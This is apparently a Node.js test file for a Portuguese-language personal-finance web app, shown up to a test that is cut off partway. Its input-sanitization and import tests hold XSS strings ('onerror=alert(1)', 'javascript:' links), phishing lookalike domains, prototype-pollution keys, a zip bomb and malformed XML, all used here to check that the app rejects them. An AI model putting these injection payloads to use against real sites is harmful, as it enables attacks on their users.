'use strict';
const { test } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const vm = require('node:vm');
const zlib = require('node:zlib');

const RAIZ = path.join(__dirname, '..');

function criarPlanilha() {
  class Aba {
    constructor(nome) { this.nome = nome; this.cel = {}; }
    getName() { return this.nome; }
    getLastRow() { let m = 0; for (const k in this.cel) { const r = +k.split(',')[0]; if (this.cel[k] !== '' && r > m) m = r; } return m; }
    getRange(r, c, nr, nc) { return new Faixa(this, r, c, nr || 1, nc || 1); }
    setFrozenRows() {}
    setColumnWidth() {}
  }
  class Faixa {
    constructor(a, r, c, nr, nc) { Object.assign(this, { a, r, c, nr, nc }); }
    getValues() {
      const o = [];
      for (let i = 0; i < this.nr; i++) {
        const l = [];
        for (let j = 0; j < this.nc; j++) { const v = this.a.cel[`${this.r + i},${this.c + j}`]; l.push(v === undefined ? '' : v); }
        o.push(l);
      }
      return o;
    }
    getValue() { return this.getValues()[0][0]; }
    setValues(v) {
      v.forEach((l, i) => l.forEach((x, j) => {
        if (typeof x === 'string' && x.startsWith('=')) throw new Error(`fórmula gravada: ${x}`);
        this.a.cel[`${this.r + i},${this.c + j}`] = x;
      }));
      return this;
    }
    setValue(x) { return this.setValues([[x]]); }
    clearContent() { for (let i = 0; i < this.nr; i++) for (let j = 0; j < this.nc; j++) delete this.a.cel[`${this.r + i},${this.c + j}`]; return this; }
    setNumberFormats() { return this; }
    setFontWeight() { return this; }
    setBackground() { return this; }
    setFontColor() { return this; }
  }
  return {
    abas: [new Aba('Página1')],
    getSheetByName(n) { return this.abas.find((a) => a.nome === n) || null; },
    insertSheet(n) { const a = new Aba(n); this.abas.push(a); return a; },
    getSheets() { return this.abas; },
    deleteSheet(a) { this.abas = this.abas.filter((x) => x !== a); },
    getUrl() { return 'https://docs.google.com/spreadsheets/d/teste'; }
  };
}

function carregarServidor(planilha) {
  const ctx = vm.createContext({
    SpreadsheetApp: { getActiveSpreadsheet: () => planilha },
    LockService: { getScriptLock: () => ({ waitLock() {}, releaseLock() {} }) },
    Utilities: { formatDate: (d) => d.toISOString().slice(0, 19) },
    PropertiesService: {}, HtmlService: {},
    Session: { getEffectiveUser: () => ({ getEmail: () => 'pessoa@example.com' }) },
    console, Intl
  });
  vm.runInContext(fs.readFileSync(path.join(RAIZ, 'Code.gs'), 'utf8'), ctx);
  return ctx;
}

function carregarPagina() {
  const app = fs.readFileSync(path.join(RAIZ, 'fonte', 'app.js'), 'utf8');
  const logica = app.split('\n').slice(2).join('\n').replace(/let S = carregar\(\);[\s\S]*$/, '');
  const cripto = app.slice(app.indexOf('const CRIPTO_OK'), app.indexOf('let botaoSenha'));
  assert.ok(logica.includes('function resumo(') && cripto.includes('function decifrar('), 'trechos da página encontrados');
  const ctx = vm.createContext({ console, Intl, URL, crypto: globalThis.crypto, TextEncoder, TextDecoder, btoa, atob, Blob, DecompressionStream });
  vm.runInContext(`var window = this, localStorage; (function(){ ${logica}${cripto}
    this.pg = { estadoInicial, normalizar, resumo, avancarMes, cicloDoBolso, diasDoCiclo, rendimentoPorquinho, lerTaxaBcb, urlBcb, linkPlanilha, lerZip, abasDoXlsx, estadoDaPlanilha, ehPlanilhaDoBolso, fgtsMes, projetarFgts, fgtsPorAno, linkGoogle, temDados, resumoDados, cifrar, decifrar, CRIPTO_OK, esc,
      lerCsv, separadorCsv, valorFatura, parcelaDaDescricao, nomeDoLancamento, perfilDaFatura, formatoNumero, formatoData, dataFatura, lancamentosDaFatura, mesDaFatura, agruparAVista, conciliarFatura, aplicarFatura, sobraramDaFatura, refFatura, totalNegativadas, faixaDoScore,
      fotoDosItens, diferencaDeItens, registrarImportacao, desfazerImportacao, importadosSemHistorico, jaCadastrado,
      migrar, DADOS_ATUAL, lerDinheiro, lerInteiro, parcelasRestantes, parcelaAtual, ritmoAnualBesteira, projetar, somarMes,
      pulouPorquinho, marcarGuardado, aportePorquinho, aporteEfetivo, totalExtras, bolsoVazio, alinharMesVazio }; }).call(this);`, ctx);
  return ctx.pg;
}

const pg = carregarPagina();

function zipar(arquivos) {
  const locais = [], central = [];
  let pos = 0;
  for (const [nome, conteudo, comprimir] of arquivos) {
    const bruto = Buffer.from(conteudo, 'utf8'), dados = comprimir ? zlib.deflateRawSync(bruto) : bruto, n = Buffer.from(nome, 'utf8');
    const lh = Buffer.alloc(30);
    lh.writeUInt32LE(0x04034b50, 0); lh.writeUInt16LE(comprimir ? 8 : 0, 8); lh.writeUInt32LE(dados.length, 18); lh.writeUInt32LE(bruto.length, 22); lh.writeUInt16LE(n.length, 26);
    const ch = Buffer.alloc(46);
    ch.writeUInt32LE(0x02014b50, 0); ch.writeUInt16LE(comprimir ? 8 : 0, 10); ch.writeUInt32LE(dados.length, 20); ch.writeUInt32LE(bruto.length, 24); ch.writeUInt16LE(n.length, 28); ch.writeUInt32LE(pos, 42);
    locais.push(lh, n, dados); central.push(ch, n);
    pos += 30 + n.length + dados.length;
  }
  const cd = Buffer.concat(central), fim = Buffer.alloc(22);
  fim.writeUInt32LE(0x06054b50, 0); fim.writeUInt16LE(arquivos.length, 8); fim.writeUInt16LE(arquivos.length, 10); fim.writeUInt32LE(cd.length, 12); fim.writeUInt32LE(pos, 16);
  const b = Buffer.concat([...locais, cd, fim]);
  return b.buffer.slice(b.byteOffset, b.byteOffset + b.length);
}

function xlsxDaPlanilha(planilha) {
  const esc = (v) => String(v).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;');
  const col = (c) => { let s = ''; for (let n = c; n > 0; n = Math.floor((n - 1) / 26)) s = String.fromCharCode(65 + ((n - 1) % 26)) + s; return s; };
  const textos = [], idx = new Map(), abas = planilha.getSheets();
  const folhas = abas.map((aba, i) => {
    const porLinha = {};
    for (const [k, v] of Object.entries(aba.cel)) { const [r, c] = k.split(',').map(Number); (porLinha[r] ||= []).push([c, v]); }
    const linhas = Object.keys(porLinha).map(Number).sort((a, b) => a - b).map((r) => `<row r="${r}">` + porLinha[r].sort((a, b) => a[0] - b[0]).map(([c, v]) => {
      const ref = col(c) + r;
      if (v === '' || v == null) return `<c r="${ref}" s="1"/>`;
      if (typeof v === 'number') return `<c r="${ref}" s="2"><v>${v}</v></c>`;
      if (aba.nome === 'Config' && c === 3) return `<c r="${ref}" t="inlineStr"><is><t xml:space="preserve">${esc(v)}</t></is></c>`;
      if (!idx.has(v)) { idx.set(v, textos.length); textos.push(v); }
      return `<c r="${ref}" t="s"><v>${idx.get(v)}</v></c>`;
    }).join('') + '</row>').join('');
    return [`xl/worksheets/sheet${i + 1}.xml`, `<?xml version="1.0"?><worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><cols><col min="1" max="1"/></cols><sheetData>${linhas}</sheetData></worksheet>`, i % 2 === 0];
  });
  const ss = textos.map((t, i) => i === 0 ? `<si><r><rPr><b/></rPr><t>${esc(t)}</t></r></si>` : `<si><t xml:space="preserve">${esc(t)}</t></si>`).join('');
  return zipar([
    ['xl/workbook.xml', `<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><sheets>${abas.map((a, i) => `<sheet name="${esc(a.nome)}" sheetId="${i + 1}" r:id="rId${i + 1}"/>`).join('')}</sheets></workbook>`, true],
    ['xl/_rels/workbook.xml.rels', `<Relationships>${abas.map((a, i) => `<Relationship Id="rId${i + 1}" Type="x" Target="worksheets/sheet${i + 1}.xml"/>`).join('')}</Relationships>`, false],
    ['xl/sharedStrings.xml', `<sst xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">${ss}</sst>`, true],
    ...folhas
  ]);
}

function exemplo() {
  return pg.normalizar({
    dados: 5, mesRef: '2027-01', salario: 4000, margem: 10,
    perfil: { nome: 'Ana Exemplo', criadoEm: '2026-12-01' },
    contas: [
      { id: 'c1', nome: 'Aluguel', categoria: 'casa', valor: 1200, parcelas: null },
      { id: 'c2', nome: 'Internet', categoria: 'casa', valor: 100, parcelas: null },
      { id: 'c3', nome: 'Streaming', categoria: 'assinaturas', valor: 40, parcelas: null },
      { id: 'c4', nome: 'Empréstimo', categoria: 'emprestimos', valor: 300, parcelas: 4 }
    ],
    cartao: { limite: 2000, itens: [
      { id: 'k1', nome: 'Fone', valor: 80, total: 3, parcelas: 2 },
      { id: 'k2', nome: 'Curso', valor: 120, total: 6, parcelas: 1 }
    ] },
    anuais: [
      { id: 'a1', nome: 'IPVA', valor: 1500, mes: 3, parcelas: 3, reservado: 0 },
      { id: 'a2', nome: 'Licenciamento', valor: 240, mes: 4, parcelas: 1, reservado: 0 }
    ],
    porquinhos: [
      { id: 'p1', nome: 'Viagem', meta: 3000, guardado: 600, ate: '2027-12', mensal: 0, onde: 'Banco Exemplo', aplicacao: 'cdb', taxa: 110 },
      { id: 'p2', nome: 'Reserva', meta: 0, guardado: 0, ate: null, mensal: 150 }
    ],
    besteira: { teto: 300, gastos: [{ id: 'b1', data: '2027-01-05', desc: 'Café', cat: 'lanche', valor: 25, mes: '2027-01' }] },
    score: { valor: 720, em: '2026-12-01' },
    negativadas: [{ id: 'n1', nome: 'Cartão antigo', valor: 1800, em: '2025-06-10' }],
    extras: [{ id: 'e1', nome: '13º salário', valor: 2000, mes: '2026-12' }],
    importacoes: [{ id: 'im1', em: '2026-12-16', hora: '14:30', arquivo: 'fatura.csv', mes: '2026-12', lancados: 1, completados: 1, tirados: 0,
      tocados: [{ id: 'k1', existia: true, antes: { id: 'k1', nome: 'Fone', valor: 80, parcelas: 3, total: 3, origem: '' } }, { id: 'k2', existia: false, antes: null }] }],
    historico: [], quitadas: [], taxas: { cdi: 13.65, ipca: 4.63, cdiEm: '2026-11-27', ipcaEm: '2026-10-01', buscadoEm: '2026-11-30' },
    fgts: { ativo: true, saldo: 10000, bruto: 5000, aliquota: 8, tr: 0.15, decimo: true, ferias: 3 }
  });
}

test('quem começa do zero recebe um estado vazio, só com a data de início', () => {
  const v = pg.estadoInicial();
  assert.equal(v.salario, 0);
  assert.equal(v.contas.length + v.cartao.itens.length + v.porquinhos.length + v.anuais.length, 0);
  assert.equal(v.perfil.nome, '');
  assert.match(v.perfil.criadoEm, /^\d{4}-\d{2}-\d{2}$/);
  assert.equal(v.fgts.ativo, false);
});

test('FGTS: depósito de 8% do bruto e rendimento de 3% ao ano mais TR', () => {
  const m = pg.fgtsMes(exemplo(), '2027-01');
  assert.equal(m.mensal, 400);
  assert.equal(m.decimo, 0);
  assert.equal(m.ferias, 0);
  assert.ok(Math.abs(m.taxa - (1.0015 * Math.pow(1.03, 1 / 12) - 1)) < 1e-12);
  assert.equal(m.rendimento, 39.7);
  assert.equal(m.saldoFinal, 10439.7);
});

test('FGTS: 13º dividido entre novembro e dezembro e adicional de 1/3 no mês das férias', () => {
  const s = exemplo();
  assert.equal(pg.fgtsMes(s, '2027-11').decimo, 200);
  assert.equal(pg.fgtsMes(s, '2027-12').decimo, 200);
  assert.equal(pg.fgtsMes(s, '2027-03').ferias, 133.33);
  s.fgts.decimo = false;
  s.fgts.bruto = 0;
  const m = pg.fgtsMes(s, '2027-11');
  assert.equal(m.decimo, 0);
  assert.equal(m.mensal, 320);
});

test('FGTS: fechar o mês atualiza o saldo só de quem ativou', () => {
  assert.equal(pg.avancarMes(exemplo(), true).estado.fgts.saldo, 10439.7);
  const s = exemplo();
  s.fgts.ativo = false;
  assert.equal(pg.avancarMes(s, true).estado.fgts.saldo, 10000);
});

test('FGTS: a estimativa de 3 anos bate com fechar o mês 36 vezes', () => {
  let s = exemplo();
  const proj = pg.projetarFgts(s, 36);
  for (let i = 0; i < 36; i++) s = pg.avancarMes(s, true).estado;
  assert.equal(proj.length, 36);
  assert.equal(proj[35].saldoFinal, s.fgts.saldo);
  const anos = pg.fgtsPorAno(proj);
  assert.equal(anos.length, 3);
  assert.equal(anos[0].ate, '2027-12');
  assert.equal(anos[0].deposito, 5333.33);
  assert.equal(anos[2].saldo, s.fgts.saldo);
});

test('FGTS: valores fora da faixa voltam ao padrão', () => {
  const n = pg.normalizar({ salario: 1, contas: [], fgts: { ativo: 'sim', saldo: -5, aliquota: 999, tr: -1, ferias: 13 } });
  assert.equal(n.fgts.ativo, false);
  assert.equal(n.fgts.saldo, 0);
  assert.equal(n.fgts.aliquota, 8);
  assert.equal(n.fgts.tr, 0.15);
  assert.equal(n.fgts.ferias, null);
  assert.equal(n.fgts.decimo, true);
  assert.equal(pg.normalizar({ salario: 1, contas: [] }).fgts.ativo, false);
});

test('resumo do mês soma contas, cartão, reservas, porquinhos e margem', () => {
  const r = pg.resumo(exemplo());
  assert.equal(r.contas, 1640);
  assert.equal(r.cartao, 200);
  assert.equal(r.anuais, 60);
  assert.equal(r.porquinhos, 350);
  assert.equal(r.margem, 400);
  assert.equal(r.guardavel, 1400);
  assert.equal(r.livre, 1450);
  assert.equal(r.devo, 1480);
  assert.equal(r.gastoBesteira, 25);
  assert.equal(r.status, 'ok');
});

test('fechar o mês desconta parcelas, quita o que acabou e enche os porquinhos', () => {
  const { estado, eventos } = pg.avancarMes(exemplo(), true);
  assert.equal(estado.mesRef, '2027-02');
  assert.equal(estado.contas.find((c) => c.id === 'c4').parcelas, 3);
  assert.deepEqual(Array.from(estado.cartao.itens, (i) => i.id), ['k1']);
  assert.ok(eventos.some((e) => e.tipo === 'quitou' && e.nome === 'Curso'));
  assert.equal(estado.porquinhos[0].guardado, 800);
  assert.equal(estado.anuais[1].reservado, 60);
  assert.equal(estado.historico.length, 1);
  assert.deepEqual(Array.from(estado.quitadas, (q) => q.nome), ['Curso']);
});

test('gasto anual fora do saldo não pesa no mês nem soma ao que já foi separado', () => {
  const s = exemplo();
  assert.equal(s.anuais[1].desconta, true);
  s.anuais[1].desconta = false;
  assert.equal(pg.resumo(s).anuais, 0);
  assert.equal(pg.resumo(s).livre, 1510);
  assert.equal(pg.avancarMes(s, true).estado.anuais[1].reservado, 0);
  s.anuais[0].desconta = false;
  s.mesRef = '2027-03';
  assert.equal(pg.resumo(s).anuais, 0);
  assert.equal(pg.normalizar({ salario: 1, contas: [], anuais: [{ nome: 'x', desconta: 'não' }] }).anuais[0].desconta, true);
});

test('mês do Bolso: segue o calendário ou vira no dia em que a fatura fecha', () => {
  const ciclo = (fech, a, m, d) => { const c = pg.cicloDoBolso(fech, new Date(a, m - 1, d)); return [c.mes, pg.diasDoCiclo(c, new Date(a, m - 1, d)).restantes]; };
  assert.deepEqual(ciclo(null, 2026, 11, 30), ['2026-11', 1]);
  assert.deepEqual(ciclo(null, 2026, 11, 1), ['2026-11', 30]);
  assert.deepEqual(ciclo(4, 2026, 11, 30), ['2026-11', 4]);
  assert.deepEqual(ciclo(4, 2026, 12, 3), ['2026-11', 1]);
  assert.deepEqual(ciclo(4, 2026, 12, 4), ['2026-12', 31]);
  assert.deepEqual(ciclo(4, 2027, 1, 2), ['2026-12', 2]);
  assert.deepEqual(ciclo(25, 2026, 11, 24), ['2026-11', 1]);
  assert.deepEqual(ciclo(25, 2026, 11, 25), ['2026-12', 30]);
  assert.deepEqual(ciclo(31, 2027, 2, 28), ['2027-03', 31]);
  assert.equal(pg.diasDoCiclo(pg.cicloDoBolso(4, new Date(2026, 10, 30)), new Date(2026, 10, 30)).passados, 26);
  assert.equal(pg.normalizar({ salario: 1, contas: [], cartao: { fechamento: 4 } }).cartao.fechamento, 4);
  for (const ruim of [0, 32, -1, '4', null]) assert.equal(pg.normalizar({ salario: 1, contas: [], cartao: { fechamento: ruim } }).cartao.fechamento, null, String(ruim));
});

test('porquinho: guarda onde está e estima quanto rende em cada aplicação', () => {
  const s = exemplo(), tx = s.taxas, perto = (a, b) => assert.ok(Math.abs(a - b) < 1e-9, `${a} != ${b}`);
  const rende = (aplicacao, taxa, guardado = 1000, taxas = tx) => pg.rendimentoPorquinho({ aplicacao, taxa, guardado }, taxas, 0.15);
  assert.equal(s.porquinhos[0].onde, 'Banco Exemplo');
  const cdb = rende('cdb', 110);
  perto(cdb.anual, 1.1 * 0.1365);
  assert.equal(cdb.mes, 11.73);
  assert.equal(cdb.isento, false);
  perto(rende('tesouroPre', 12).anual, 0.12);
  perto(rende('tesouroIpca', 6).anual, 1.0463 * 1.06 - 1);
  assert.equal(rende('lci', 95).isento, true);
  perto(rende('poupanca', null).mensal, 1.005 * 1.0015 - 1);
  perto(rende('poupanca', null, 1000, { cdi: 7, ipca: null }).mensal, Math.pow(1 + 7.1 * 0.7 / 100, 1 / 12) * 1.0015 - 1);
  assert.equal(rende('parado', null), null);
  assert.equal(rende('', 100), null);
  assert.equal(rende('cdb', 110, 1000, { cdi: null, ipca: null }).falta, 'cdi');
  assert.equal(rende('tesouroIpca', 6, 1000, { cdi: 13, ipca: null }).falta, 'ipca');
  assert.equal(rende('cdbPre', null).falta, 'taxa');
  const n = pg.normalizar({ salario: 1, contas: [], taxas: { cdi: 500, ipca: '4' },
    porquinhos: [{ onde: `<b>${'x'.repeat(80)}`, aplicacao: '__proto__', taxa: -3 }, { aplicacao: 'toString', taxa: 1e6 }] });
  assert.equal(n.porquinhos[0].onde.length, 40);
  assert.equal(n.porquinhos[0].aplicacao, '');
  assert.equal(n.porquinhos[0].taxa, null);
  assert.equal(n.porquinhos[1].aplicacao, '');
  assert.equal(n.porquinhos[1].taxa, null);
  assert.deepEqual({ ...n.taxas }, { cdi: null, ipca: null, cdiEm: '', ipcaEm: '', buscadoEm: '' });
});

test('taxas do Banco Central: só aceita a resposta no formato da série', () => {
  assert.equal(pg.urlBcb(4389), 'https://api.bcb.gov.br/dados/serie/bcdata.sgs.4389/dados/ultimos/1?formato=json');
  assert.deepEqual({ ...pg.lerTaxaBcb([{ data: '27/11/2026', valor: '13.65' }]) }, { valor: 13.65, data: '2026-11-27' });
  assert.deepEqual({ ...pg.lerTaxaBcb([{ data: '01/10/2026', valor: '4.63' }]) }, { valor: 4.63, data: '2026-10-01' });
  for (const ruim of [null, {}, [], [{}], [{ data: '27/11/2026', valor: 13.65 }], [{ data: '2026-11-27', valor: '13.65' }],
    [{ data: '27/11/2026', valor: '<b>1</b>' }], [{ data: '27/11/2026', valor: '0' }], [{ data: '27/11/2026', valor: '150' }],
    [{ data: '27/11/2026', valor: '1e3' }], [{ data: '27/11/2026', valor: '13.65' }, { data: '28/11/2026', valor: '13.65' }]]) {
    assert.equal(pg.lerTaxaBcb(ruim), null, JSON.stringify(ruim));
  }
  const n = pg.normalizar({ salario: 1, contas: [], taxas: { cdi: 13.65, cdiEm: '27/11/2026', ipcaEm: '<x>', buscadoEm: '2026-11-30' } });
  assert.deepEqual({ ...n.taxas }, { cdi: 13.65, ipca: null, cdiEm: '', ipcaEm: '', buscadoEm: '2026-11-30' });
});

test('fechar o mês pode somar o rendimento estimado de cada porquinho', () => {
  const sem = pg.avancarMes(exemplo(), true);
  assert.equal(sem.estado.porquinhos[0].guardado, 800);
  assert.equal(sem.rendeu, 0);
  const com = pg.avancarMes(exemplo(), true, true);
  assert.equal(com.rendeu, 7.04);
  assert.equal(com.estado.porquinhos[0].guardado, 807.04);
  assert.equal(com.estado.porquinhos[1].guardado, 150);
  const s = exemplo();
  s.porquinhos[0].guardado = 2995;
  s.porquinhos[0].mensal = 1;
  const meta = pg.avancarMes(s, false, true);
  assert.ok(meta.eventos.some((e) => e.tipo === 'meta' && e.nome === 'Viagem'));
  s.taxas.cdi = null;
  assert.equal(pg.avancarMes(s, true, true).rendeu, 0);
});

test('nome do perfil perde espaços e caracteres de controle', () => {
  assert.equal(pg.normalizar({ salario: 1, contas: [], perfil: { nome: '  <b>Ana</b>\u0000 ' } }).perfil.nome, '<b>Ana</b>');
});

test('dados adulterados são limpos antes de chegar à tela', () => {
  const mal = {
    salario: 1e300, margem: 999, mesRef: '2026-12',
    contas: [null, 7, { id: '"><img src=x onerror=alert(1)>', nome: `A\u0000B${'x'.repeat(500)}`, categoria: 'constructor', valor: Infinity, parcelas: -3 }],
    cartao: { itens: [{ id: 'ok-1', nome: '<script>', valor: '12', parcelas: 9999 }] },
    anuais: [{ mes: 13, parcelas: 99 }], porquinhos: [{ ate: '2027-13', meta: 'x' }],
    besteira: { gastos: [{ data: '2026-12-01<svg onload=alert(1)>', mes: '<b>', cat: '__proto__', desc: 'oi' }] },
    historico: [{ mes: '2026-11', salario: '<img>' }, { mes: '<x>' }],
    quitadas: [{ nome: 'q', mes: '20<i>' }, { nome: 'q2', mes: '2026-10', onde: '<b>' }]
  };
  const n = pg.normalizar(JSON.parse(JSON.stringify(mal)));
  const c0 = n.contas[0];
  assert.equal(n.contas.length, 1);
  assert.match(c0.id, /^[A-Za-z0-9_-]+$/);
  assert.equal(c0.categoria, 'outros');
  assert.equal(c0.valor, 0);
  assert.equal(c0.parcelas, null);
  assert.equal(c0.nome.length, 120);
  assert.ok(!c0.nome.includes('\u0000'));
  assert.equal(n.salario, 0);
  assert.equal(n.margem, 50);
  assert.equal(n.cartao.itens[0].valor, 0);
  assert.equal(n.cartao.itens[0].parcelas, null);
  assert.equal(n.anuais[0].mes, null);
  assert.equal(n.anuais[0].parcelas, 1);
  assert.equal(n.porquinhos[0].ate, null);
  assert.equal(n.porquinhos[0].meta, 0);
  assert.equal(n.besteira.gastos[0].data, '');
  assert.equal(n.besteira.gastos[0].mes, '2026-12');
  assert.equal(n.besteira.gastos[0].cat, 'outros');
  assert.equal(n.historico.length, 1);
  assert.equal(n.historico[0].salario, 0);
  assert.equal(n.quitadas.length, 1);
  assert.equal(n.quitadas[0].onde, 'Conta');
  assert.doesNotMatch(JSON.stringify([c0.id, n.besteira.gastos[0].data, n.quitadas[0].mes]), /onerror|onload|<img|<svg|<script/);
});

test('onde salvar: só aceita o link de um app do Google Apps Script', () => {
  const id = 'AKfycbx1234567890abcdefghijklmnopqrstuvwxyz_-ABCDEFG';
  assert.equal(pg.linkGoogle(`https://script.google.com/macros/s/${id}/exec`), `https://script.google.com/macros/s/${id}/exec`);
  assert.equal(pg.linkGoogle(`  https://script.google.com/macros/s/${id}/exec?usp=sharing#x `), `https://script.google.com/macros/s/${id}/exec`);
  assert.equal(pg.linkGoogle(`https://script.google.com/macros/u/1/s/${id}/exec`), `https://script.google.com/macros/u/1/s/${id}/exec`);
  assert.equal(pg.linkGoogle(`https://script.google.com/a/macros/empresa.com.br/s/${id}/exec`), `https://script.google.com/a/macros/empresa.com.br/s/${id}/exec`);
  for (const ruim of [
    ['java', 'script:alert(1)'].join(''),
    `http://script.google.com/macros/s/${id}/exec`,
    `https://script.google.com.golpe.com/macros/s/${id}/exec`,
    `https://golpe.com/?https://script.google.com/macros/s/${id}/exec`,
    `https://usuario@script.google.com/macros/s/${id}/exec`,
    `https://script.google.com:8443/macros/s/${id}/exec`,
    `https://script.google.com/macros/s/${id}/dev`,
    'https://script.google.com/macros/s/curto/exec',
    `https://script.google.com/macros/s/${id}/exec/../../d/x/edit`,
    '', null
  ]) assert.equal(pg.linkGoogle(ruim), '', String(ruim));
});

test('onde salvar: resumo mostra o que existe antes de substituir', () => {
  assert.equal(pg.temDados(pg.estadoInicial()), false);
  assert.equal(pg.temDados(exemplo()), true);
  assert.equal(pg.resumoDados(exemplo()), 'salário de R$ 4.000,00, 4 contas, 2 compras no cartão, 2 porquinhos, 1 entrada extra, mês de janeiro de 2027');
  assert.equal(pg.resumoDados(pg.normalizar({ salario: 4000, mesRef: '2027-01' })), 'salário de R$ 4.000,00, 0 contas, 0 compras no cartão, 0 porquinhos, mês de janeiro de 2027', 'sem extra, nada de entrada extra no resumo');
  assert.equal(pg.temDados(pg.normalizar({ extras: [{ id: 'e1', nome: 'Bico', valor: 50, mes: '2027-01' }] })), true, 'só com dinheiro extra já há o que substituir');
});

test('link da planilha: só aceita o endereço do Google Sheets', () => {
  const ok = 'https://docs.google.com/spreadsheets/d/1DZuyVQ-GgzXbhDxrhgbEHkzo8X0HGytNuooir8iDAq8/edit';
  assert.equal(pg.linkPlanilha(ok), ok);
  for (const ruim of [['java', 'script:alert(1)'].join(''), 'https://docs.google.com.golpe.com/spreadsheets/d/1DZuyVQ-GgzXbhDxrhgbEHkzo8X0HGytNuooir8iDAq8',
    'http://docs.google.com/spreadsheets/d/1DZuyVQ-GgzXbhDxrhgbEHkzo8X0HGytNuooir8iDAq8', 'https://docs.google.com/spreadsheets/d/curto', '"><img>', null]) {
    assert.equal(pg.linkPlanilha(ruim), '', String(ruim));
  }
});

test('textos livres são escapados antes de ir para a tela', () => {
  assert.equal(pg.esc('<b>"x"&\''), '&lt;b&gt;&quot;x&quot;&amp;&#39;');
});

test('backup com senha: abre com a senha certa e recusa o resto', async () => {
  assert.ok(pg.CRIPTO_OK);
  const json = JSON.stringify(exemplo());
  const arq = await pg.cifrar(json, 'senha-forte-123');
  const o = JSON.parse(arq);
  assert.equal(o.formato, 'bolso-em-dia-cifrado');
  assert.equal(o.iter, 600000);
  assert.ok(!arq.includes('Aluguel') && !arq.includes('4000'));
  assert.equal(await pg.decifrar(o, 'senha-forte-123'), json);
  await assert.rejects(pg.decifrar(o, 'senha-errada'));
  await assert.rejects(pg.decifrar({ ...o, dados: `${o.dados.slice(0, -8)}AAAAAAAA` }, 'senha-forte-123'));
  await assert.rejects(pg.decifrar({ ...o, iter: 1e12 }, 'x'));
});

test('servidor: cria as abas, devolve os mesmos dados e detecta conflito', () => {
  const planilha = criarPlanilha();
  const srv = carregarServidor(planilha);
  const dados = exemplo();
  const inicio = srv.carregarDados();
  assert.equal(inicio.vazio, true);
  assert.equal(inicio.conta, 'pessoa@example.com');
  const s1 = srv.salvarDados(JSON.stringify(dados), 0);
  assert.equal(s1.ok, true);
  assert.equal(s1.versao, 1);
  assert.equal(planilha.getSheetByName('Página1'), null);
  assert.deepEqual(planilha.getSheets().map((a) => a.nome), ['Contas', 'Cartão', 'Anuais', 'Porquinhos', 'Besteiras', 'Meses', 'Quitadas', 'Negativadas', 'Dinheiro extra', 'Importações', 'Config']);
  assert.equal(JSON.stringify(pg.normalizar(srv.carregarDados().estado)), JSON.stringify(pg.normalizar(dados)));
  assert.equal(srv.salvarDados(JSON.stringify(dados), 0).conflito, true);
});

test('servidor: guarda se o gasto anual desconta do saldo e completa a coluna em planilha antiga', () => {
  const planilha = criarPlanilha();
  const srv = carregarServidor(planilha);
  const dados = exemplo();
  dados.anuais[1].desconta = false;
  dados.cartao.fechamento = 4;
  srv.salvarDados(JSON.stringify(dados), 0);
  assert.deepEqual(Array.from(srv.carregarDados().estado.anuais, (a) => a.desconta), [true, false]);
  assert.equal(srv.carregarDados().estado.cartao.fechamento, 4);
  const aba = planilha.getSheetByName('Anuais');
  assert.equal(aba.getRange(1, 7).getValue(), 'Desconta do saldo do mês (sim ou não)');
  for (const k of Object.keys(aba.cel)) if (k.endsWith(',7')) delete aba.cel[k];
  assert.deepEqual(Array.from(srv.carregarDados().estado.anuais, (a) => a.desconta), [true, true]);
  aba.cel['3,7'] = 'Nao';
  assert.equal(srv.carregarDados().estado.anuais[1].desconta, false);
  srv.salvarDados(JSON.stringify(dados), 1);
  assert.equal(aba.getRange(1, 7).getValue(), 'Desconta do saldo do mês (sim ou não)');
  assert.equal(aba.getRange(1, 6).getValue(), 'Já separado (só à vista)');
});

test('importar: a planilha baixada do Google em .xlsx volta com os mesmos dados', async () => {
  const planilha = criarPlanilha();
  const srv = carregarServidor(planilha);
  const dados = exemplo();
  dados.contas[0].nome = 'Café & <pão> "da" esquina';
  dados.contas[1].nome = '=1+1';
  dados.anuais[1].desconta = false;
  dados.cartao.fechamento = 4;
  srv.salvarDados(JSON.stringify(dados), 0);
  const abas = await pg.abasDoXlsx(xlsxDaPlanilha(planilha));
  assert.ok(pg.ehPlanilhaDoBolso(abas));
  assert.equal(JSON.stringify(pg.normalizar(pg.estadoDaPlanilha(abas))), JSON.stringify(pg.normalizar(dados)));
  assert.equal(pg.ehPlanilhaDoBolso({ Planilha1: [['a']] }), false);
  const proto = await pg.abasDoXlsx(zipar([['xl/workbook.xml', '<workbook><sheets><sheet name="__proto__" r:id="rId1"/></sheets></workbook>', true],
    ['xl/_rels/workbook.xml.rels', '<Relationships><Relationship Id="rId1" Target="worksheets/sheet1.xml"/></Relationships>', false],
    ['xl/worksheets/sheet1.xml', '<worksheet><sheetData><row r="1"><c r="A1" t="inlineStr"><is><t>Chave</t></is></c></row></sheetData></worksheet>', true]]));
  assert.equal(Object.getPrototypeOf(proto), null);
  assert.equal(pg.ehPlanilhaDoBolso(proto), false);
  await assert.rejects(pg.abasDoXlsx(new ArrayBuffer(10)));
  await assert.rejects(pg.abasDoXlsx(zipar([['outro.txt', 'oi', true]])));
  const bomba = zipar([['xl/workbook.xml', 'x'.repeat(11 * 1024 * 1024), true]]);
  await assert.rejects(pg.abasDoXlsx(bomba), /grande demais/);
});

const XML_PATOLOGICO = 1024 * 1024;
const TEMPO_PATOLOGICO = 3000;

test('importar: planilha com XML sem fechamento não trava a leitura', async () => {
  const encher = (pedaco) => pedaco.repeat(Math.ceil(XML_PATOLOGICO / pedaco.length));
  const folha = (corpo) => `<worksheet><sheetData>${corpo}</sheetData></worksheet>`;
  const montar = (compartilhadas, corpo) => zipar([
    ['xl/workbook.xml', '<workbook><sheets><sheet name="Config" r:id="rId1"/></sheets></workbook>', true],
    ['xl/_rels/workbook.xml.rels', '<Relationships><Relationship Id="rId1" Target="worksheets/sheet1.xml"/></Relationships>', false],
    ['xl/sharedStrings.xml', `<sst>${compartilhadas}</sst>`, true],
    ['xl/worksheets/sheet1.xml', folha(corpo), true]
  ]);
  const medir = async (buf) => { const t0 = Date.now(); const abas = await pg.abasDoXlsx(buf); return { ms: Date.now() - t0, abas }; };

  const si = await medir(montar(encher('<si>'), ''));
